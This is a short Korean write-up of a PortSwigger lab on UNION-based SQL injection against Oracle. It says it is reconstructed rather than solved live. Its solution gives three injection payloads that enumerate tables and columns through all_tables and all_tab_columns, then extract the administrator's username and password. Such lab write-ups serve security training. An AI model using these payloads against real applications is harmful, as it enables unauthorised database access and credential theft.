# UNION 공격으로 DB 내용 나열 (Oracle)

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

Oracle에서 사용자 테이블을 찾아 administrator 비밀번호를 얻는다.

## 풀이

Oracle은 `information_schema` 대신 `all_tables` / `all_tab_columns` 를 쓴다.

```
' UNION SELECT table_name, NULL FROM all_tables--
' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name='USERS_ABCDE'--
' UNION SELECT USERNAME_ABC, PASSWORD_XYZ FROM USERS_ABCDE--
```

## 포인트

- Oracle 데이터 딕셔너리의 테이블·컬럼명은 보통 **대문자**로 저장된다. `WHERE table_name=...` 비교 시 주의.
